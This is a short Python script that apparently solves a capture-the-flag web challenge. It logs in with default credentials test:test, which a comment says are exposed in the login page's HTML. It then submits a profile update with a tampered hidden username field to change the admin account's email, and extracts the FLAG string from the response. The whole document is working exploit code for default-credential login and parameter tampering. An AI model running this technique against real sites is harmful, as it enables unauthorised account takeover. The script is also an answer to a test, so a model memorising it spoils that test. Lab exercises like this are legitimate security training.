import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
def call(p, data=None):
    if data is not None: data = urllib.parse.urlencode(data).encode()
    return op.open(base + p, data).read().decode(errors='replace')
# default creds test:test (HTML comment on the login page)
call('/login', {'username': 'test', 'password': 'test'})
# /profile trusts the hidden username field: update admin's email
body = call('/profile', {'email': 'x@example.com', 'username': 'admin'})
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: print(body[-600:]); sys.exit(1)
print(m.group(0))
